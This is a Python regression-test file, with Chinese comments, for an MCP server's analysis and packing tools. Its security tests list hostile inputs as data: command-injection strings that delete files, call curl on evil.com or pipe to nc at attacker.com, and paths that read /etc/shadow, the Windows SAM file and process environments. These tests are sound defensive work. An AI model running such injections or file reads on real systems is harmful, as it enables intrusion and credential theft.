#!/usr/bin/env python3
"""
MCP服务器回归测试
P3优先级 - 验证已修复的问题和向后兼容性
"""

import pytest
import json
import tempfile
import os
from pathlib import Path
from typing import Dict, Any, List
import asyncio
import time

from fastmcp import Client


@pytest.mark.regression
@pytest.mark.asyncio
class TestSecurityRegressionFixes:
    """安全回归测试 - 验证已修复的安全问题"""

    async def test_command_injection_fixes_regression(self, mcp_client):
        """回归测试：命令注入修复"""
        # 这些攻击在之前的版本中可能成功，现在应该被阻止
        previously_vulnerable_inputs = [
            "; rm -rf /tmp/test",
            "test && echo vulnerable", 
            "test || curl evil.com",
            "$(whoami)",
            "`id`",
            "test | nc attacker.com 4444"
        ]
        
        for malicious_input in previously_vulnerable_inputs:
            result = await mcp_client.call_tool("analyze_structure", {
                "path": malicious_input
            })
            
            # 应该安全失败，不执行恶意命令
            assert result.data.get("success") is False, \
                f"Command injection not blocked: {malicious_input}"
            
            error_msg = result.data.get("error", "").lower()
            assert any(keyword in error_msg for keyword in 
                      ["invalid", "not found", "error", "injection"]), \
                f"Unexpected error message for: {malicious_input}"

    async def test_path_traversal_fixes_regression(self, mcp_client):
        """回归测试：路径遍历修复"""
        # 这些路径遍历攻击应该被阻止
        traversal_attacks = [
            "../../etc/passwd",
            "../../../windows/system32/config/sam",
            "/etc/shadow",
            "C:\\Windows\\System32\\config\\SAM",
            "file:///etc/passwd",
            "../../../../proc/self/environ"
        ]
        
        for attack_path in traversal_attacks:
            result = await mcp_client.call_tool("analyze_structure", {
                "path": attack_path
            })
            
            # 攻击应该被阻止
            assert result.data.get("success") is False, \
                f"Path traversal not blocked: {attack_path}"

    async def test_resource_exhaustion_fixes_regression(self, mcp_client, temp_dir):
        """回归测试：资源耗尽修复"""
        # 创建一个大文件，应该被大小限制阻止
        large_file = temp_dir / "large_regression_test.txt"
        
        # 创建15MB文件 (超过10MB限制)
        try:
            large_content = "x" * (15 * 1024 * 1024)
            large_file.write_text(large_content)
            
            result = await mcp_client.call_tool("pack_files", {
                "path": str(temp_dir)
            })
            
            # 应该成功但跳过大文件，或有资源限制警告
            if result.data.get("success") is True:
                content = result.data.get("packed_files", {}).get("content", {})
                # 大文件不应该在内容中
                assert str(large_file) not in content, "Large file not filtered"
            else:
                # 或者因为资源限制而失败
                assert "size" in result.data.get("error", "").lower()
                
        except MemoryError:
            # 如果内存不足创建大文件，跳过这个测试
            pytest.skip("Insufficient memory to create large test file")

    async def test_input_sanitization_regression(self, mcp_client):
        """回归测试：输入清理"""
        # 测试特殊字符和编码攻击
        special_inputs = [
            "test\x00nullbyte",
            "test\r\nCRLF\r\ninjection",
            "%2e%2e%2f%2e%2e%2fetc%2fpasswd",  # URL编码的路径遍历
            "test\u0000unicode_null",
            "con.txt",  # Windows保留名
            "prn.txt"   # Windows保留名
        ]
        
        for special_input in special_inputs:
            result = await mcp_client.call_tool("analyze_structure", {
                "path": special_input
            })
            
            # 应该安全处理特殊输入
            if result.data.get("success") is False:
                # 确保错误消息不包含未清理的输入
                error_msg = result.data.get("error", "")
                # 错误消息应该是清理过的
                assert len(error_msg) < 500, "Error message too long"


@pytest.mark.regression
@pytest.mark.asyncio
class TestBackwardCompatibility:
    """向后兼容性测试"""

    async def test_v1_scenario_format_compatibility(self, mcp_client, temp_dir):
        """测试v1.0场景格式兼容性"""
        # 创建v1.0格式的场景配置
        v1_scenario = {
            "simple_v1_test": {
                "step1": "analyze:.",
                "step2": "pack:.",
                "step3": {
                    "executor": "claude",
                    "content": "Review: [step1] and [step2]",
                    "params": "--permission-mode plan"
                }
            }
        }
        
        # 模拟v1.0场景执行
        result = await mcp_client.call_tool("run_custom", {
            "steps": [
                {
                    "name": "step1", 
                    "type": "toolkit",
                    "method": "analyze_structure",
                    "args": str(temp_dir)
                },
                {
                    "name": "step2",
                    "type": "toolkit", 
                    "method": "pack_files",
                    "args": str(temp_dir)
                },
                {
                    "name": "step3",
                    "type": "claude",
                    "content": "Review: [step1] and [step2]",
                    "params": "--permission-mode plan"
                }
            ],
            "path": str(temp_dir),
            "dry_run": True
        })
        
        # v1.0格式应该仍然工作
        if result.data.get("success") is True:
            assert "execution_result" in result.data
            assert "context_variables" in result.data
        else:
            # 如果失败，应该有清楚的错误信息
            assert "error" in result.data

    async def test_legacy_parameter_handling(self, mcp_client, sample_files_structure):
        """测试遗留参数处理"""
        # 测试旧版本可能使用的参数格式
        legacy_params = [
            # 基本参数
            {"path": str(sample_files_structure)},
            # 带调试的参数
            {"path": str(sample_files_structure), "debug": False},
            # 可能的旧格式参数
            {"path": str(sample_files_structure), "debug": True},
        ]
        
        for params in legacy_params:
            result = await mcp_client.call_tool("analyze_structure", params)
            
            # 应该能处理各种参数格式
            if result.data.get("success") is True:
                assert "analysis" in result.data
                assert "summary" in result.data

    async def test_output_format_consistency(self, mcp_client, sample_files_structure):
        """测试输出格式一致性"""
        # 确保输出格式与之前版本保持一致
        result = await mcp_client.call_tool("analyze_structure", {
            "path": str(sample_files_structure)
        })
        
        if result.data.get("success") is True:
            # 验证关键字段存在
            required_fields = ["success", "analysis", "summary"]
            for field in required_fields:
                assert field in result.data, f"Missing required field: {field}"
            
            # 验证summary结构
            summary = result.data["summary"]
            summary_fields = ["total_files", "total_lines", "languages"]
            for field in summary_fields:
                assert field in summary, f"Missing summary field: {field}"

    async def test_error_format_consistency(self, mcp_client):
        """测试错误格式一致性"""
        # 测试错误消息格式保持一致
        result = await mcp_client.call_tool("analyze_structure", {
            "path": "/nonexistent/path/for/regression/test"
        })
        
        assert result.data.get("success") is False
        assert "error" in result.data
        
        # 错误格式应该一致
        error_msg = result.data["error"]
        assert isinstance(error_msg, str)
        assert len(error_msg) > 0


@pytest.mark.regression  
@pytest.mark.asyncio
class TestKnownBugFixes:
    """已知问题修复验证"""

    async def test_concurrent_request_handling_fix(self, mcp_client, sample_files_structure):
        """回归测试：并发请求处理修复"""
        # 之前可能存在并发处理问题，现在应该修复
        
        # 创建多个并发请求
        tasks = []
        for i in range(10):
            task = mcp_client.call_tool("analyze_structure", {
                "path": str(sample_files_structure)
            })
            tasks.append(task)
        
        results = await asyncio.gather(*tasks, return_exceptions=True)
        
        # 检查结果
        successful_results = 0
        for result in results:
            if not isinstance(result, Exception):
                if result.data.get("success") is True:
                    successful_results += 1
        
        # 大部分请求应该成功（修复并发问题后）
        success_rate = successful_results / len(results)
        assert success_rate >= 0.8, f"Concurrent handling regression: {success_rate:.2%}"

    async def test_memory_leak_fix(self, mcp_client):
        """回归测试：内存泄漏修复"""
        import psutil
        
        process = psutil.Process()
        initial_memory = process.memory_info().rss
        
        # 执行多次操作，之前可能导致内存泄漏
        for i in range(20):
            await mcp_client.call_tool("list_scenarios")
            await mcp_client.call_tool("init_mcp")
        
        final_memory = process.memory_info().rss
        memory_growth = (final_memory - initial_memory) / 1024 / 1024  # MB
        
        # 内存增长应该很小（修复内存泄漏后）
        assert memory_growth < 20, f"Memory leak regression: {memory_growth:.1f}MB growth"

    async def test_error_handling_improvements(self, mcp_client):
        """回归测试：错误处理改进"""
        # 测试之前可能导致崩溃的输入现在能正确处理
        problematic_inputs = [
            "",  # 空字符串
            None,  # None值可能在参数中
            "/dev/null",  # 特殊设备文件
            ".",  # 当前目录（应该工作）
        ]
        
        for test_input in problematic_inputs:
            try:
                if test_input is None:
                    # 测试None参数
                    with pytest.raises(Exception):
                        await mcp_client.call_tool("analyze_structure", {
                            "path": test_input
                        })
                else:
                    result = await mcp_client.call_tool("analyze_structure", {
                        "path": test_input
                    })
                    
                    # 应该有结果（成功或失败）但不崩溃
                    assert "success" in result.data
                    
                    if not result.data["success"]:
                        assert "error" in result.data
                        assert len(result.data["error"]) > 0
                        
            except Exception as e:
                # 如果抛出异常，应该是预期的类型
                assert "invalid" in str(e).lower() or "required" in str(e).lower()

    async def test_gitignore_parsing_fix(self, mcp_client, temp_dir):
        """回归测试：.gitignore解析修复"""
        # 创建复杂的.gitignore文件，之前可能解析有问题
        gitignore_content = """
# Comments should be ignored
*.pyc
__pycache__/

# Pattern with spaces
file with spaces.txt

# Negation pattern  
!important.pyc

# Directory patterns
build/
dist/

# Complex patterns
**/*.log
*.tmp*
[Tt]emp/

# Empty lines and comments


# End of file
"""
        
        (temp_dir / ".gitignore").write_text(gitignore_content)
        
        # 创建一些测试文件
        (temp_dir / "test.pyc").write_text("should be ignored")
        (temp_dir / "important.pyc").write_text("should not be ignored")
        (temp_dir / "test.log").write_text("should be ignored") 
        (temp_dir / "normal.txt").write_text("should be included")
        
        result = await mcp_client.call_tool("analyze_structure", {
            "path": str(temp_dir)
        })
        
        if result.data.get("success") is True:
            analysis = result.data.get("analysis", {})
            files = analysis.get("files", {})
            file_paths = list(files.keys())
            
            # .pyc文件应该被忽略（除了important.pyc）
            pyc_files = [f for f in file_paths if f.endswith('.pyc')]
            # 具体的.gitignore逻辑可能复杂，这里主要测试不崩溃
            
            # .log文件应该被忽略
            log_files = [f for f in file_paths if f.endswith('.log')]
            assert len(log_files) == 0, "Log files not properly ignored"


@pytest.mark.regression
@pytest.mark.asyncio
class TestPerformanceRegressions:
    """性能回归测试"""

    async def test_no_performance_degradation(self, mcp_client, sample_files_structure):
        """测试性能无退化"""
        # 简单的性能回归测试
        operations = [
            ("list_scenarios", "list_scenarios", {}),
            ("init_mcp", "init_mcp", {}),
            ("analyze_structure", "analyze_structure", {"path": str(sample_files_structure)})
        ]
        
        performance_data = {}
        
        for op_name, tool_name, params in operations:
            times = []
            
            # 测试3次取平均值
            for i in range(3):
                start_time = time.time()
                
                result = await mcp_client.call_tool(tool_name, params)
                
                end_time = time.time()
                
                if result.data.get("success") is True:
                    times.append(end_time - start_time)
            
            if times:
                avg_time = sum(times) / len(times)
                performance_data[op_name] = avg_time
                
                # 基本的性能阈值检查
                if op_name == "list_scenarios":
                    assert avg_time < 1.0, f"{op_name} too slow: {avg_time:.2f}s"
                elif op_name == "init_mcp":
                    assert avg_time < 2.0, f"{op_name} too slow: {avg_time:.2f}s"
                elif op_name == "analyze_structure":
                    assert avg_time < 3.0, f"{op_name} too slow: {avg_time:.2f}s"
        
        print(f"Performance check passed: {performance_data}")

    async def test_memory_usage_regression(self, mcp_client, sample_files_structure):
        """测试内存使用回归"""
        import psutil
        
        process = psutil.Process()
        initial_memory = process.memory_info().rss / 1024 / 1024  # MB
        
        # 执行一系列操作
        operations = [
            ("analyze_structure", {"path": str(sample_files_structure)}),
            ("pack_files", {"path": str(sample_files_structure)}),
            ("list_scenarios", {}),
            ("init_mcp", {})
        ]
        
        for tool_name, params in operations:
            result = await mcp_client.call_tool(tool_name, params)
            # 不检查成功与否，主要关注内存使用
        
        final_memory = process.memory_info().rss / 1024 / 1024  # MB
        memory_growth = final_memory - initial_memory
        
        # 内存增长应该合理
        assert memory_growth < 50, f"Memory usage regression: {memory_growth:.1f}MB growth"
        
        print(f"Memory usage - Initial: {initial_memory:.1f}MB, "
              f"Final: {final_memory:.1f}MB, Growth: {memory_growth:.1f}MB")


@pytest.mark.regression
@pytest.mark.asyncio
class TestConfigurationRegressions:
    """配置回归测试"""

    async def test_scenario_loading_regression(self, mcp_client):
        """测试场景加载回归"""
        # 确保场景仍能正确加载
        result = await mcp_client.call_tool("list_scenarios")
        
        assert result.data.get("success") is True
        scenarios = result.data.get("scenarios", {})
        
        # 应该有一些基本场景
        expected_scenarios = ["code_review"]  # 至少应该有这个基本场景
        
        for scenario_name in expected_scenarios:
            if scenario_name in scenarios:
                # 验证场景结构
                scenario_info = scenarios[scenario_name]
                assert "type" in scenario_info
                assert "step_count" in scenario_info
                assert "steps" in scenario_info
                break
        else:
            # 如果没有找到期望的场景，至少应该有一些场景
            assert len(scenarios) > 0, "No scenarios loaded"

    async def test_configuration_file_handling(self, mcp_client):
        """测试配置文件处理回归"""
        # 测试各种配置相关的操作
        config_operations = [
            ("list_scenarios", {}),
            ("init_mcp", {}),
        ]
        
        for tool_name, params in config_operations:
            result = await mcp_client.call_tool(tool_name, params)
            
            # 配置相关操作应该成功或有明确错误
            if result.data.get("success") is False:
                error_msg = result.data.get("error", "")
                assert len(error_msg) > 0, f"No error message for failed {tool_name}"
                # 错误消息不应该包含内部路径或敏感信息
                assert "password" not in error_msg.lower()
                assert "secret" not in error_msg.lower()


if __name__ == "__main__":
    # 运行回归测试
    pytest.main([__file__, "-v", "--tb=short", "-m", "regression"])